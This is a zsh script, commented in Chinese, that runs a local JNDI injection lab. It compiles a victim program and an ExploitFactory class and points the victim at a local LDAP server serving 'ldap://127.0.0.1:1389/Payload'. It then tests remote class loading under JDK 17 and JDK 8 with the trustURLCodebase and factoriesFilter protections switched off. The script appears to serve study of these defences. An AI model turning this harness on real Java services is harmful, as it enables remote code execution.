#!/bin/zsh
# JNDI 靶场一键脚本：所有结论都来自本地实测（JDK 17 + Docker JDK 8u504）
# 用法：cd 到本目录后 ./play.sh

set -e
cd "$(dirname "$0")"

echo "=== 0. 清理旧标记 ==="
MARK=$(java -XshowSettings:properties -version 2>&1 | awk '/java.io.tmpdir/{sub(/.*= /,"");print}')
rm -f "${MARK}jndi-pwned.txt"
echo "本地标记路径: ${MARK}jndi-pwned.txt"

echo "\n=== 1. 编译 ==="
javac -cp victim -d victim src/Victim.java src/DebugRef.java
javac -d classes src/ExploitFactory.java
cp classes/ExploitFactory.class local/
javac --release 8 -d classes8 src/ExploitFactory.java
javac --release 8 -d victim src/Victim.java
echo "classes/ = Java 17 字节码 (major 61)；classes8/ = Java 8 字节码 (major 52)"

echo "\n=== 2. 启动 LDAP + HTTP 服务（另一个终端执行，本脚本假设已启动） ==="
echo "  python3 -u ldap_server.py http://127.0.0.1:8000/ 1389 8000"
echo "  若要用 Docker 客户端，把 codebase 换成 http://host.docker.internal:8000/"
read -r -s -k 1 $'服务已启动后按任意键继续...\n'

echo "\n=== 3. 路径A：JDK17 默认，远程 codebase —— 预期失败 ==="
java -cp victim Victim 'ldap://127.0.0.1:1389/Payload' 2>&1 | head -5
echo "结果：只返回 Reference，无 EXPLOIT 输出"

echo "\n=== 4. 路径A3：JDK17 放开两道闸门 —— 预期成功 ==="
java -Djdk.jndi.ldap.object.factoriesFilter='*' \
     -Dcom.sun.jndi.ldap.object.trustURLCodebase=true \
     -cp victim Victim 'ldap://127.0.0.1:1389/Payload' 2>&1 | head -8
echo "服务端日志应能看到 GET /ExploitFactory.class 200"

echo "\n=== 5. 路径B2：JDK17 + 本地 factory（不回 codebase）—— 预期成功 ==="
echo "需要先用 '-' 作 codebase 重启服务：python3 -u ldap_server.py - 1389 8000"
read -r -s -k 1 $'已切换后按任意键继续...\n'
java -Djdk.jndi.ldap.object.factoriesFilter='*' \
     -cp victim:local Victim 'ldap://127.0.0.1:1389/Payload' 2>&1 | head -8

echo "\n=== 6. 路径C：Docker JDK8 + trustURLCodebase=true —— 预期成功 ==="
echo "需要把 classes8/ExploitFactory.class 拷到 classes/，并用 host.docker.internal 作 codebase"
cp classes/ExploitFactory.class /tmp/ExploitFactory.class.jdk17
cp classes8/ExploitFactory.class classes/ExploitFactory.class
docker run --rm --add-host=host.docker.internal:host-gateway \
  -v "$(pwd)/victim:/app" -w /app rasp-bypass-lab:jdk8 \
  java -Dcom.sun.jndi.ldap.object.trustURLCodebase=true \
  -cp /app Victim 'ldap://host.docker.internal:1389/Payload' 2>&1 | head -8
mv /tmp/ExploitFactory.class.jdk17 classes/ExploitFactory.class

echo "\n=== 完成 ==="
echo "标记文件: ${MARK}jndi-pwned.txt"
cat "${MARK}jndi-pwned.txt" 2>/dev/null || true
